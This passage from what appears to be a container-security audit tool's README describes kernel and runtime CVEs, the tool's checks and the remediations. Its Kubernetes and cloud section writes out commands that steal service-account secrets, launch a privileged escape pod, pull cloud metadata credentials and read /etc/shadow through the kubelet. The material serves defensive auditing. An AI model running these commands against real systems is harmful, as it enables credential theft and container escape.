A reference-count flaw in the kernel's RDS (Reliable Datagram Sockets) zerocopy send path: a failed zerocopy send drops a pinned page reference it shouldn't, and the public exploit chains this with `io_uring` fixed buffers to make the kernel believe it still holds a valid page after that page has been freed and reused by the page cache — yielding the same controlled page-cache overwrite primitive as Copy Fail, reached through a different subsystem. The underlying bug dates to kernel 4.17 (2018); the working PoC additionally needs `io_uring` features present in roughly 6.6+. Two independent gates must both be open: the `rds`/`rds_tcp` modules loadable, and `io_uring` reachable — many distributions (Ubuntu included) already blacklist RDS by default, which alone breaks the chain.

The engine runs a `compound` check cross-referencing the RDS module audit (check 47) with the `io_uring` reachability probe (check 48); a finding is most actionable when both gates are present.

Remediation:
- Apply the distribution kernel update backporting the RDS zerocopy fix — confirm the exact fixed package version against your vendor tracker, as backports vary
- If RDS is not in use (rare outside Oracle RAC/InfiniBand HPC clusters), blacklist `rds`/`rds_tcp`; on 6.6+ also disable `io_uring` for unprivileged tasks (`kernel.io_uring_disabled=2`) to close the second half of the chain
- Either control alone breaks the documented exploit — you don't need both, but confirm at least one is genuinely in place

#### CVE-2026-43503 -- DirtyClone (CRITICAL)

Disclosed by JFrog Security Research on June 25 2026, found while auditing the earlier Dirty Frag fixes. The fourth member of the DirtyFrag family: `__pskb_copy_fclone()` (and `skb_shift()`) drop the `SKBFL_SHARED_FRAG` safety marker during internal packet cloning — the same flag the original Dirty Frag mitigation introduced to mark file-backed page-cache memory shared into a socket buffer. With the marker lost, an attacker-controlled cloned packet routed through an IPsec/XFRM tunnel undergoes in-place decryption that writes attacker-chosen bytes into the page cache of a privileged binary. **Critically, a kernel patched only for the original Dirty Frag CVEs (CVE-2026-43284/-43500) remains exploitable via this path** — full protection needs the entire patch series. CVE-2026-43503 and CVE-2026-46300 (Fragnesia) are one upstream remediation split across two CVE IDs (the CNA assigned 43503 to the *second* commit) and ship together in vendor advisories — treat them as a pair.

The engine runs a `compound` check: kernel version before the per-series fix, plus presence/loadability of the `esp4`/`esp6`/`rxrpc` in-place-decryption modules. The core vulnerable code (`__pskb_copy_fclone`, `skb_shift`) is in core `skbuff` and isn't module-gated, so kernel version is the authoritative signal.

Remediation:
- Apply the distribution kernel update (mainline fix commit `48f6a5356a33`, first fixed tag v7.1-rc5) and **reboot** — verify `uname -r` reflects the patched kernel
- Interim: blacklist `esp4`/`esp6`/`rxrpc` and drop caches (WARNING: breaks IPsec/VPN and AFS where used)
- Defence-in-depth: disable unprivileged user namespaces to cut the `CAP_NET_ADMIN` acquisition path
- Do not rely on file-integrity tooling — the on-disk binary is never modified

#### CVE-2026-46243 -- CIFSwitch (HIGH)

Disclosed by Asim Manizada on May 28 2026; the bug itself dates to 2007. The kernel's CIFS client registers the `cifs.spnego` key type without validating that key-creation requests actually originate from kernel CIFS. Any unprivileged process can forge a `request_key("cifs.spnego", ...)` call with attacker-controlled fields, and because the default `cifs.spnego` request-key rule launches the `cifs.upcall` helper as root, that rootful helper runs with attacker-supplied parameters — including a target process namespace to pivot into before performing a privileged NSS lookup, which can be hijacked to load an attacker-controlled NSS module as root. Exploitability requires three things together: an unpatched kernel, `cifs-utils` installed with default config, and unprivileged user namespaces enabled — the researcher confirmed it across roughly 30 distro/edition combinations meeting those conditions.

The engine runs a `compound` check (kernel version plus `cifs` module presence), with a supporting `kallsyms_sym` check for `cifs_spnego_key_type` where `/proc/kallsyms` is readable.

Remediation:
- Apply the distribution kernel update (upstream fix commit `3da1fdf4efbc`)
- Interim options: remove `cifs-utils` if SMB mounts aren't needed; delete `/etc/request-key.d/cifs.spnego.conf` (breaks Kerberos-authenticated CIFS mounts only); blacklist the `cifs` module (breaks all CIFS/SMB mounts); or disable unprivileged user namespaces, which removes the namespace-pivot step without affecting CIFS mounts
- SELinux enforcing mode is an effective mitigation even on an unpatched kernel — confirm enforcement status (check 11)

#### CVE-2026-43284 -- Dirty Frag ESP (CRITICAL)

Disclosed May 2026 by Hyunwoo Kim. The IPsec ESP half of the Dirty Frag chain: the xfrm-ESP receive fast path performs in-place decryption over paged fragments (attached via `splice`/`sendfile`/`MSG_SPLICE_PAGES`) that the kernel does not privately own, letting a local user write attacker-controlled plaintext at any chosen offset in the page cache in a single deterministic operation — no race window. Confirmed active in-the-wild exploitation across Ubuntu 24.04, RHEL 10, Debian 12, Amazon Linux 2023, and SUSE 16.

The engine runs a `compound` check (kernel version plus `esp4`/`esp6` module reachability); a single `socket(AF_INET, SOCK_RAW, IPPROTO_ESP)` call auto-loads the module, so "not currently loaded" is not evidence of safety without a blacklist entry.

Remediation:
- Apply the kernel patch immediately (fixed in 6.18.25+, 6.19.14+, or 7.0+)
- Interim: blacklist `esp4`/`esp6` (WARNING: breaks IPsec/VPN tunnels — evaluate operational impact first)
- If IPsec is in active use, prioritise the kernel patch over module blacklisting

#### CVE-2026-43500 -- Dirty Frag RxRPC (CRITICAL)

The RxRPC half of the Dirty Frag chain (used by the AFS filesystem client protocol), performing the same unauthorized in-place decryption over pages it doesn't own as CVE-2026-43284, through a different code path that handles the ESP path's edge cases — the two CVEs together produce a substantially more reliable combined exploit than either alone. **As of disclosure, no distro had shipped a kernel patch for this specific CVE** — module blacklisting was the only available mitigation.

The engine runs a `compound` check (kernel version plus `rxrpc` module reachability), same auto-load caveat as the ESP variant.

Remediation:
- Blacklist `rxrpc` immediately (NOTE: breaks AFS filesystem client if in use — verify before deploying)
- Apply the kernel patch once available for your distribution
- Applying the CVE-2026-43284 (esp4/esp6) mitigation alone is **not sufficient** — this path is independently exploitable

#### CVE-2026-46331 -- pedit COW (HIGH)

A partial copy-on-write page-cache corruption flaw in the kernel's `net/sched` `act_pedit` traffic-control action: `tcf_pedit_act()` derives its writable-range check from a static hint that omits a runtime header offset, so writes inside the per-key loop can land outside the COW'd region and mutate bytes still shared with the page cache. A public, author-verified PoC ("packet_edit_meme") appeared on GitHub within 24 hours of CVE assignment and poisons the page-cached image of setuid-root `/bin/su` directly to a root shell — deterministic, no race. Requires `CAP_NET_ADMIN`, which unprivileged users can obtain via namespace-local capabilities where unprivileged user namespaces are enabled (default on Debian/Ubuntu). Same page-cache-poisoning outcome as Copy Fail and the DirtyFrag family, but a separate subsystem and module gate, so it's tracked as its own entry.

The engine runs a `compound` check (kernel version plus `act_pedit` module presence/loadability).

Remediation:
- Install the patched distribution kernel (upstream fixed in v7.1-rc7) and reboot; confirm against your vendor advisory
- Interim: `act_pedit` auto-loads the moment a pedit rule is referenced, so a plain blacklist is insufficient — use an install override (`install act_pedit /bin/true`) plus `rmmod` if currently loaded. Most hosts run no tc pedit rules and can disable it safely
- Defence-in-depth: disable unprivileged user namespaces to remove the namespace-local `CAP_NET_ADMIN` path (breaks rootless containers and browser sandboxes — evaluate first)
- Treat any host suspected of running the exploit as fully compromised regardless of file-integrity results — the on-disk binary is never touched

#### CVE-2024-1086 -- Flipping Pages (CRITICAL)

A use-after-free in the kernel's `nf_tables` netfilter component: `nft_verdict_init()` allows positive values as a drop error within the hook verdict, causing `nf_hook_slow()` to double-free the associated memory. Present in the kernel for over a decade before discovery. Weaponised in RansomHub and Akira ransomware campaigns (confirmed by CISA) for post-compromise privilege escalation, and a public PoC achieves root with 99.4% reliability on Debian, Ubuntu, and kernelCTF images. Requires unprivileged user namespaces and `nf_tables` loaded — both common defaults.

The engine runs a `compound` check (kernel version plus `nf_tables` module reachability).

Remediation:
- Patch the kernel immediately (fixed in 5.15.149+, 6.1.76+, or 6.6.15+)
- Interim: blacklist `nf_tables` (WARNING: removes nftables firewall support — verify your firewall/NAT setup before applying; see the worked example earlier in this README on checking for an active ruleset first)
- Additional hardening: `kernel.unprivileged_userns_clone=0` removes the exploit's namespace prerequisite
- Note: the exploit does not work on v6.4+ kernels with `CONFIG_INIT_ON_ALLOC_DEFAULT_ON=y` (e.g. Ubuntu 6.5+) — check your kernel's build config as a partial-mitigation signal while patching is scheduled

#### CVE-2025-21756 -- Attack of the Vsock (HIGH)

A use-after-free in the kernel's vsock (Virtual Socket) subsystem: during transport reassignment, `transport->release()` calls `vsock_remove_bound()` without checking whether the socket was actually bound, causing a reference count to hit zero and the vsock object to be freed prematurely — a subsequent `vsock_bind()` then touches freed memory. The public exploit uses `vsock_diag_dump` (not confined by AppArmor) to defeat KASLR by brute-forcing kernel addresses, then crafts fake kernel structures to hijack control flow. Vsock is the VM-to-host communication channel in cloud/hypervisor deployments — a broken trust boundary there is significant; in containers where vsock is exposed it also yields root and potential escape.

The engine runs a `compound` check (kernel version plus `vsock`/`vmw_vsock_vmci_transport` module reachability).

Remediation:
- Patch to v6.6.82+, v6.12.19+, v6.1.134+, or your distribution's equivalent
- If vsock isn't required, blacklist `vmw_vsock_vmci_transport` and `vsock`
- On hypervisor hosts, evaluate whether guest-to-host vsock channels are actually necessary and restrict accordingly

#### CVE-2025-38352 -- Chronomaly (HIGH)

A race condition in the kernel's POSIX CPU timer handling: an exiting task that has already passed `exit_notify()` can call `handle_posix_cpu_timers()` from IRQ context while being reaped concurrently by its parent or a debugger; a concurrent `posix_cpu_timer_del()` fails to detect the in-flight timer state, producing a use-after-free. CISA confirmed exploitation against Android devices; a full working PoC ("Chronomaly" by farazsth98) was published against Linux 6.6-series kernels in January 2026. No root or special capabilities needed to trigger — any container user can attempt the race.

The engine runs a `kernel_version` check against the affected range.

Remediation:
- Patch to 6.16.0+ or your distribution's backport for the 5.15/6.1/6.6/6.12 series
- No effective module-level interim mitigation exists for this one — patching is the only remediation
- Prioritise multi-tenant container hosts and CI/CD nodes running untrusted code

#### CVE-2025-38617 -- Packet Socket Race (HIGH)

A use-after-free in the kernel's packet socket subsystem (`net/packet`): a race between `packet_set_ring()` and `packet_notifier()` around a released lock lets a `NETDEV_UP` event be processed against ring-buffer structures that are being torn down. Present since Linux 2.6.12 (2005); the fix is a two-line lock-window closure. The kernelCTF submission's exploit chain specifically defeats `CONFIG_RANDOM_KMALLOC_CACHES` and `CONFIG_SLAB_VIRTUAL` — modern kernel heap-hardening mitigations — through a four-stage exploit building increasingly powerful primitives, and demonstrates container escape directly. Requires `CAP_NET_RAW`, obtainable via unprivileged user namespaces (default on Debian/Ubuntu).

The engine runs a `compound` check against the affected version range with an `AF_PACKET` socket reachability signal.

Remediation:
- Patch to kernel 6.16+
- As a prerequisite control, disable unprivileged user namespaces to block the `CAP_NET_RAW` elevation path — this doesn't patch the bug but removes the primary unprivileged access route
- Monitor for backports on your 5.15/6.1/6.6/6.12 LTS series

#### CVE-2023-0386 -- OverlayFS SetUID Copy-Up (FUSE) Privilege Escalation (HIGH)

An improper-ownership-management flaw in OverlayFS: copying a setuid file with capabilities from a `nosuid`-mounted lower layer into an upper layer that permits setuid execution mishandles the UID mapping, letting a local user execute the resulting setuid binary with privileges they shouldn't have. OverlayFS is the default storage driver for Docker, containerd, and most container runtimes, so this affects essentially every container deployment using overlay storage. On the CISA KEV list with confirmed active exploitation.

The engine runs a `kernel_version` check against the affected range plus `overlay` module context.

Remediation:
- Patch to the fixed kernel version for your series
- Run containers as non-root (`runAsNonRoot: true`) with `allowPrivilegeEscalation: false` — this limits the blast radius of the setuid escalation even pre-patch
- Apply `readOnlyRootFilesystem: true` where feasible
- Check the CISA KEV entry for the latest confirmed exploitation details

> **Note on CVE ID history:** this entry shares its CVE identifier's history with a data-quality fix made during the v4.5 pass — CVE-2025-38352 was previously mis-tagged onto this OverlayFS entry; the OverlayFS bug's correct identifier is CVE-2023-0386, and CVE-2025-38352 belongs to the unrelated Chronomaly POSIX-CPU-timer entry above. Verify against NVD if you maintain external references to the old tagging.

#### CVE-2022-0847 -- DirtyPipe (HIGH)

The direct ancestor of Copy Fail and the Dirty Frag family: an unprivileged process can overwrite read-only page-cache entries backed by files — including files reachable only via a read-only bind mount — by splicing pipe pages with the `PIPE_BUF_FLAG_CAN_MERGE` flag left unset. A public PoC was published within 24 hours of disclosure, and in-container exploitation against Kubernetes was demonstrated publicly; this was one of the most widely weaponised container-escape bugs of 2022-2023.

The engine runs a `kernel_version` check against the affected range (5.8 through 5.16.10 / 5.15.24 / 5.10.101).

Remediation:
- Patch to 5.15.25+, 5.16.11+, or 5.10.102+
- This CVE is now several years old — if a host is still in the affected range, treat it as behind on security updates generally, not just exposed to this one issue

#### CVE-2016-5195 -- DirtyCOW (CRITICAL)

A race condition in the kernel's copy-on-write handling allowing an unprivileged user to write to read-only memory mappings — present for nine years before discovery, affecting any kernel below 4.8.3. Weaponised in real-world attacks including the DirtyCow Android rootkit, and included in virtually every container-escape toolkit (deepce, CDK) as a standard technique.

The engine runs a `kernel_version` check against the affected range.

Remediation:
- Update the kernel immediately if below 4.8.3
- A kernel this far behind is very likely also vulnerable to numerous other critical CVEs — treat the host as fully compromised and prioritise a full patch cycle, not just this one CVE

#### CVE-2026-43121 -- io_uring zcrx Freelist OOB (HIGH)

A race condition in the kernel's `io_uring` zero-copy-receive (zcrx) subsystem: `io_zcrx_put_niov_uref()` uses a non-atomic read-then-decrement on a reference counter serialized by a lock that a concurrent scrub path (`io_zcrx_scrub()`) doesn't hold, letting a network I/O vector be pushed onto the freelist twice — subsequent freelist pushes then write out of bounds past the allocated array into adjacent slab memory. The `oss-security` disclosure thread mixed confirmed technical analysis with a disputed, unverified exploitation write-up — treat the underlying race and OOB write as real, but "working public LPE PoC" as unconfirmed pending independent verification.

The engine runs a `kernel_version` check against the affected range, complemented by the general `io_uring` reachability probe (check 48).

Remediation:
- Update to a kernel containing the fix (stable 6.18.16+, commit `003049b1c4fb`) — verify the post-reboot running kernel is the fixed build rather than trusting a blog-post date
- Reduce `io_uring` attack surface where it isn't required: `kernel.io_uring_disabled=2`, or block `io_uring_setup`/`io_uring_enter`/`io_uring_register` via seccomp

#### CVE-2022-47939 -- ksmbd Tree-Disconnect UAF (CRITICAL)

A use-after-free in the kernel's in-tree SMB3 server (`ksmbd`): handling an `SMB2_TREE_DISCONNECT` request terminates the tree connection without clearing the associated pointer, which is later dereferenced — triggerable **remotely, without authentication**, by causing tree-disconnect commands to be reprocessed. ZDI scored this 10.0 (NVD 9.8). `ksmbd` is not enabled by default on most distributions, so exposed systems are relatively rare, but where it is enabled and network-reachable this is unauthenticated remote kernel code execution.

The engine runs a `compound` check: kernel in the affected 5.15-5.19 range **and** the `ksmbd` module loaded; kernels ≥ 6.x clear the version check regardless of module state.

Remediation:
- Update the kernel to 5.15.61+ or 5.19.2+ (any later series is unaffected)
- If in-kernel SMB serving isn't required, unload and blacklist `ksmbd`; prefer userspace Samba where an SMB server is actually needed
- Restrict TCP/445 exposure via host firewalling and network policy; verify `ksmbd` isn't auto-loaded in container images

#### CVE-2026-41326 -- Kata CopyFile Symlink Subversion (HIGH)

An authorization-bypass and symlink-following flaw (CWE-61) in the `CopyFile` API of the Kata Containers `kata-agent` — the guest-side interface the host shim uses to manage container lifecycle and transfer files. The agent's policy engine validates the destination *path* of a write but ignores file type and payload: an attacker with host-level access to the `kata-agent` socket creates a symlink via one `CopyFile` call, then writes through it via a second, and the agent blindly follows it — overwriting a target inside the guest. This is a **host-to-guest** integrity violation, most severe for Confidential VMs whose entire security model assumes the guest is isolated from an untrusted host.

The engine tracks this as `check_type=manual`; live detection is `check_kata_agent_socket` (check 50), which flags presence/accessibility of the agent socket from the current context.

Remediation:
- Upgrade Kata Containers to ≥ 3.29.0 (also shipped in OpenShift 4.19.34 and equivalent vendor releases)
- Restrict and authenticate access to the `kata-agent` socket so only the trusted shim can reach it
- Where a custom agent policy is used, validate symlink targets and reject `CopyFile` writes whose resolved path escapes the permitted directory
- Treat any pre-3.29.0 agent as integrity-compromised for CVM deployments specifically

#### CVE-2026-46680 -- containerd runAsNonRoot Bypass (HIGH)

An input-validation bug in containerd: a container launched with a numeric `User` directive too large to parse as a 32-bit integer gets that value treated as a *username* instead and resolved against the image's `/etc/passwd` — a crafted image mapping that oversized numeric string to root (UID 0) causes the container to run as root despite Kubernetes' `runAsNonRoot` control being set. Closely related to the earlier CVE-2024-40635 (same overflow/wraparound class). No public exploit code, but the mechanism is simple and requires only a crafted image.

The engine tracks this as `check_type=manual`; the observable end-state (running as UID 0 without userns remapping) is caught by check 27.

Remediation:
- Upgrade containerd to ≥ 1.7.32, 2.0.9, 2.2.4, or 2.3.1 (2.1.x is end-of-life with no fix — migrate off it)
- Enforce a specific numeric `runAsUser` in the Pod securityContext — this overrides the image `USER` directive and prevents the bypass regardless of containerd version
- Kubernetes ≥ 1.34 enforces `runAsNonRoot` correctly regardless of this bug
- Admit only trusted images; use policy (OPA/Kyverno) to reject `USER` values ≥ 2147483647

#### CVE-2026-55686 -- Podman WORKDIR Symlink Host Write (MEDIUM)

A symlink-following flaw in Podman/libpod: a malicious image whose `WORKDIR` path contains a symlink can cause Podman, during host-side working-directory creation, to create a directory at the symlink's target on the host filesystem. A race-dependent variant can also modify ownership of an existing host path. Impact is bounded — the attacker controls the target path but not arbitrary file contents — and no weaponised PoC is public.

The engine tracks this as `check_type=manual`; `component_fixed` is marked `VERIFY` pending confirmation of the exact fixed Podman version from GHSA-q6r4-3wmg-fwcq.

Remediation:
- Upgrade Podman/libpod to the fixed release (confirm the version from the GHSA once published)
- Run only trusted images; treat images with a symlinked `WORKDIR` as suspicious
- Covered behaviourally by the existing symlink/masked-path race checks and the writable-mount checks in this tool

#### CVE-2026-41579 -- runc /dev Symlink Limited Host Write (MEDIUM)

A low-severity flaw in runc's rootfs preparation: `setupPtmx` and `setupDevSymlinks` create `/dev` symlinks during container setup, and a malicious image supplying a crafted symlink could obtain limited host filesystem write access — the same bug class as the November 2025 runc masked-path/symlink CVEs, missed during that hardening pass. Runc's own analysis considers the resulting write access too narrow to be an arbitrary host-file overwrite; released without an embargo specifically because severity is low.

The engine tracks this as `check_type=manual`; the broader vulnerable-runc-version condition and related masked-path CVEs are caught by check 26.

Remediation:
- Update runc to ≥ 1.4.3 or ≥ 1.5.0-rc3, and ensure containerd/Docker actually ship the patched binary
- Run only trusted images

#### CVE-2019-5736 -- runc /proc/self/exe Host Binary Overwrite (CRITICAL)

The original runc container escape, and still on the CISA KEV list. Because runc did not open its own executable with `O_CLOEXEC`, a container process running as root can open `/proc/self/exe` — a magic-link back to the host runc binary — and use the leaked, still-open file descriptor to overwrite the host binary from inside the container. Triggerable either via a malicious image run with `runc run`, or by an attacker with write access inside a container later attached via `runc exec`. Once the host runc binary is replaced, the next container start/exec on that host executes attacker code as root. Public PoCs and a Metasploit module exist.

Detection is a three-state model, not a version compare, since host runc is normally invisible from inside a container: check 52's live version probe gives a definitive verdict when reachable; absent that, check 27's user-namespace-remapping signal shows whether the escape *precondition* (in-container root mapping to host root) is present. A remapped root blocks this specific overwrite regardless of runc version, and downgrades the finding accordingly.

Remediation:
- Upgrade runc to ≥ 1.0-rc7 and confirm the host's Docker/containerd/CRI-O ship the patched binary (Docker ≥ 18.09.2) — verify with `runc --version` on the host, not inside a container
- Strongest available control short of upgrading: user-namespace remapping, which makes this specific overwrite path fail regardless of runc version
- Avoid `exec` into untrusted running containers; run only trusted images

#### CVE-2024-21626 -- runc process.cwd Leaked-FD Container Breakout (Leaky Vessels) (CRITICAL)

An order-of-operations breakout in runc ≤ 1.1.11: an internal file-descriptor leak lets a newly spawned container process inherit a working directory that resolves into the host filesystem namespace, because runc didn't verify the final working directory stayed inside the container mount namespace after `chdir`. Triggerable via a malicious image on `runc run`/`docker build` (including via `FROM`/`ONBUILD`), or from inside a running container via `runc exec`; variant attacks extend this to overwriting semi-arbitrary host binaries for a complete escape. Public PoCs exist for both vectors; not CISA KEV-listed. The Leaky Vessels BuildKit sibling CVEs (CVE-2024-23651/23652/23653) are intentionally out of scope — they're image-build tooling, not the container runtime.

Like CVE-2019-5736, this uses a three-state model. Its one genuinely useful in-container signal: runc 1.1.12's actual fix is a check that a process's working directory stays inside the container root, so a `/proc/*/cwd` symlink resolving onto the host filesystem is strong evidence of an in-progress or successful breakout — though a clean result there means "no active breakout observed," not "patched," since a fresh malicious image can still trigger the underlying leak.

Remediation:
- Upgrade runc to ≥ 1.1.12 and rebuild/re-pull anything that bundles it (Docker, containerd, CRI-O); apply managed-Kubernetes node updates per your provider; verify with `runc --version` on the host
- Interim/defence-in-depth: treat `FROM`/`ONBUILD` base images as untrusted input; disabling unprivileged user namespaces shrinks the surrounding escalation surface without fixing the underlying fd leak

#### CVE-2022-0492 -- cgroup release_agent Escape (HIGH)

An improper-authentication flaw in cgroup v1's `release_agent` mechanism: `cgroup_release_agent_write()` didn't verify the writing process actually had the privilege normally required to set the `release_agent` program. A process with `CAP_SYS_ADMIN` — including one obtained inside a new user+cgroup namespace on a misconfigured system — can point `release_agent` at an attacker-controlled program, which the kernel then executes on the **host**, outside all container namespaces, when the last task in the cgroup exits. On the CISA KEV list; the release-agent escape is a one-click technique implemented in both CDK and deepce and is one of the most widely documented container escapes in existence.

This is a dual-nature entry: primary detection is behavioural (the writable-`release_agent` probe, check 12, plus the `/sys` mount logic in check 19), but the engine also surfaces NVD kernel version data as a supporting signal since the upstream fix was itself a hardening change.

Remediation:
- Migrate workloads to cgroup v2, which has no `release_agent`
- Mount cgroupfs read-only inside containers; drop `CAP_SYS_ADMIN` from application containers
- Apply seccomp to block `mount(2)`/`unshare(2)`/`clone(2)` with namespace flags; enforce Pod Security Admission at `restricted`

#### Check 48 -- io_uring exposure (CVE-2026-43121 and the io_uring LPE class) (HIGH)

io_uring's shared submission/completion rings and registered buffers are a recurring local-privilege-escalation surface; CVE-2026-43121 is an out-of-bounds access in the zero-copy receive (`zcrx`) path. The check probes whether `io_uring_setup(2)` is reachable and reads the `io_uring_disabled` sysctl state — reachability from a container means an unprivileged process has the syscall surface needed to drive this class of bug against the host kernel.

```bash
# Reachability probe (read-only): can the syscall be issued at all?
# (the script attempts io_uring_setup and checks /proc/sys/kernel/io_uring_disabled)
```

Remediation: Set `kernel.io_uring_disabled=2` to disable io_uring for unprivileged users (or `1`/`0` per your workload need). Block `io_uring_setup(2)`/`io_uring_enter(2)`/`io_uring_register(2)` via a seccomp profile where the workload doesn't use io_uring. Keep the kernel patched.

#### Check 49 -- kTLS / sockmap ULP exposure (TLS ULP use-after-free class) (MEDIUM)

Attaching the kernel-TLS ULP (`setsockopt(TCP_ULP, "tls")`) and sockmap manipulation have produced a "reverse order" use-after-free class (e.g. `tls_sk_proto_close()` UAF) with no assigned CVE at time of writing. The check tests whether the TLS ULP can be attached from this context, confirming the attack surface is present.

Remediation: Where the workload doesn't need kTLS, block the ULP attach via seccomp on `setsockopt(2)` for `TCP_ULP`, or restrict with an LSM/BPF policy. Keep the kernel patched for the sockmap/ULP UAF fixes.

#### Check 50 -- Kata Containers agent socket exposure (CVE-2026-41326 CopyFile) (HIGH/MEDIUM)

Kata runs each container in a lightweight VM with an in-guest agent reached over a vsock/unix socket. CVE-2026-41326 is a symlink-subversion flaw in the agent's `CopyFile` handling that lets a crafted copy operation write outside the intended path. The check looks for a reachable Kata agent socket / shared directory from the container vantage.

Remediation: Update the Kata agent/runtime to a patched release. Restrict access to the agent socket and shared-directory paths; do not expose them to workload containers.

#### Check 51 -- KVM/arm64 vGIC-ITS guest-to-host exposure (CVE-2026-46316 ITScape) (HIGH/INFO)

An arm64-specific KVM flaw in the virtual GIC Interrupt Translation Service (ITS) emulation allows a malicious guest to reach host memory. This check is **architecture-aware**: on x86_64 it reports not-applicable; on arm64 it distinguishes a KVM host (`/dev/kvm` present) from a guest vantage (GICv3/ITS present, no `/dev/kvm`) and scores accordingly.

Remediation: Patch the host kernel's KVM/arm64 ITS emulation. This is a hypervisor-boundary issue — relevant to nested-virt and Kata/Firecracker-style isolation on arm64, not classic namespace containers. See check 60 for the x86 equivalent.

#### Check 60 -- KVM/x86 shadow-MMU exposure (CVE-2026-64561 Zapscape / CVE-2026-53359 Januscape) (HIGH/MEDIUM/INFO)

The x86 counterpart to check 51. Both Zapscape and Januscape are use-after-frees in KVM/x86's shadow-MMU code, reached by creating a VM through `/dev/kvm`. The reach is wider than "nested-virt guest→host": on RHEL / AlmaLinux / Rocky / CloudLinux families `/dev/kvm` is world-writable (0666), so any local user — or a process in a container with `/dev/kvm` exposed — can open it, build a throwaway guest, and drive the shadow-MMU UAF against the host kernel without already being inside a nested guest. That is a direct unprivileged-to-root LPE on those distros and a container-to-host escape wherever `/dev/kvm` is reachable.

```bash
# What check 60 reads (read-only) — never opens /dev/kvm, no ioctls, no VM
uname -m
stat -c '%A %a %U:%G' /dev/kvm      # 0666 => world-writable, the RHEL-family default
test -w /dev/kvm && echo "writable from this context"
cat /sys/module/kvm_intel/parameters/nested 2>/dev/null   # or kvm_amd
```

Remediation: Do not expose `/dev/kvm` to application containers — remove the device mount. On RHEL-family hosts, restrict `/dev/kvm` to a trusted `kvm` group (udev rule, mode 0660) rather than the default 0666. Patch the host kernel for both CVEs: Zapscape commit `2abd5287f083`, Januscape commit `81ccda30b4e8` plus its companion CVE-2026-46113 (`0cb2af2ea66a`). Where nested virtualization isn't required, disable it (`kvm_intel`/`kvm_amd` `nested=0`).

#### Check 52 -- Container runtime versions (CVE-2019-5736, CVE-2024-21626 runc escapes) (CRITICAL/MEDIUM/INFO)

Reads any reachable runc / containerd / cri-o binary version (`<binary> --version`, never executing untrusted output) to flag the well-known runc escapes: CVE-2019-5736 (overwrite of the host `runc` binary via `/proc/self/exe`) and CVE-2024-21626 (the `/sys/fs/cgroup` working-directory fd leak, "Leaky Vessels"). Uses a three-state verdict — a reachable version is compared directly; if none is reachable but the process is in-container root, it reports the runc-escape preconditions as *potentially exposed*; otherwise *unknown*, never silently *safe*. The verdict is cross-consumed by the `cve_checks.conf` entries for those two CVEs.

```bash
# CVE-2019-5736 concept: a malicious container overwrites the host runc binary
# via /proc/self/exe during exec, gaining host code execution on next runc use.
```

Remediation: Keep runc ≥ 1.1.12 (and rebuild/re-pull anything bundling it — Docker, containerd, CRI-O); apply managed-Kubernetes node updates. Run containers as non-root and enable user namespaces to blunt both CVEs.

#### Check 54 -- DRM render-node exposure (CVE-2026-46215 GEM change_handle UAF) (HIGH/MEDIUM/INFO)

GPU render nodes (`/dev/dri/renderD*`, `card*`) exposed into a container are a kernel attack surface; CVE-2026-46215 is a use-after-free in the DRM GEM `change_handle` path (kernels ≥ 6.18). The check reports render-node reachability and gates on kernel version.

Remediation: Do not expose `/dev/dri/*` to containers that don't need GPU access. Where GPU access is required, patch the host kernel and constrain the device with an appropriate device cgroup / seccomp policy.

#### Check 55 -- XFS reflink exposure (CVE-2026-64600 RefluXFS) (HIGH/MEDIUM/INFO)

A race in the XFS copy-on-write direct-I/O path: on a reflink-enabled XFS volume an unprivileged local user can overwrite the on-disk contents of any file they can **read** — `/etc/passwd`, a setuid-root binary — and gain root. The write lands below the inode path, preserving owner/permissions/timestamps and the setuid bit, surviving reboot with no kernel log. The check parses `/proc/mounts` for XFS mounts and uses read-only `xfs_info` to detect `reflink=1`; where the volume is shared with the host, overwriting host-side files is a container-escape primitive.

Remediation: Patch the kernel to a fixed build (6.12.96 / 6.18.39 / 7.1.4 or distro backport). There is no runtime toggle — reflink can't be disabled on a live filesystem. Avoid co-locating attacker-writable directories with high-value targets on the same reflink volume; remove unnecessary setuid-root binaries.

#### Check 56 -- net/sched tc-action exposure (CVE-2026-53264 act_api UAF) (HIGH/MEDIUM/INFO)

A use-after-free race in `tcf_idr_check_alloc()` (net/sched/act_api.c): concurrent NEWTFILTER/DELFILTER lets a lookup raise a refcount on a freed tc-action, giving local root (CVSS 7.8, public PoC). Reaching it needs the ability to configure tc — `CAP_NET_ADMIN`, held directly or obtained via an unprivileged user+network namespace — which is a classic container escalation vector. The check reports whether that route plus the `act_gact`/`cls_flower` modules are available.

Remediation: Patch the kernel (upstream commit `5057e1aca011` or distro backport). Disable unprivileged user namespaces where rootless containers aren't required (`kernel.unprivileged_userns_clone=0` / `user.max_user_namespaces=0`). Drop `CAP_NET_ADMIN` from workloads that don't manage networking.

</details>

<details>
<summary><h3>Kubernetes and cloud</h3></summary>

#### Check 6 -- Service account token and RBAC (HIGH-CRITICAL)

```bash
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
APISERVER=https://kubernetes.default.svc

# What can this token do?
curl -s -H "Authorization: Bearer $TOKEN" \
  $APISERVER/apis/authorization.k8s.io/v1/selfsubjectaccessreviews

# If it has secrets access
curl -s -H "Authorization: Bearer $TOKEN" $APISERVER/api/v1/secrets

# If it can create pods -- launch a privileged escape pod
curl -s -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' \
  $APISERVER/api/v1/namespaces/default/pods -d @evil-privileged-pod.json
```

Remediation:

```yaml
spec:
  automountServiceAccountToken: false
```

Audit permissions with `kubectl auth can-i --list`.

#### Check 7 -- Environment variable secret leakage (MEDIUM)

```bash
printenv
cat /proc/1/environ | tr '\0' '\n'
```

Remediation: Mount secrets as files rather than env vars. Use an external secrets manager. Rotate anything exposed.

#### Check 15 -- Cloud IMDS (CRITICAL)

```bash
# AWS
curl http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>

# GCP
curl -H "Metadata-Flavor: Google" \
  http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token

# Azure
curl -H "Metadata:true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"
```

Remediation: Enforce IMDSv2 on AWS. Use Workload Identity on GCP/Azure. Block `169.254.169.254` via NetworkPolicy.

#### Check 16 -- Kubelet API unauthenticated (CRITICAL)

```bash
curl -sk https://<node-ip>:10250/pods
curl -sk https://<node-ip>:10250/run/<namespace>/<pod>/<container> \
  -d "cmd=cat /etc/shadow"
curl http://<node-ip>:10255/pods
```

Remediation: Set `--anonymous-auth=false` and `--authorization-mode=Webhook` on the kubelet.

#### Check 20 -- Secret mount directories (HIGH)

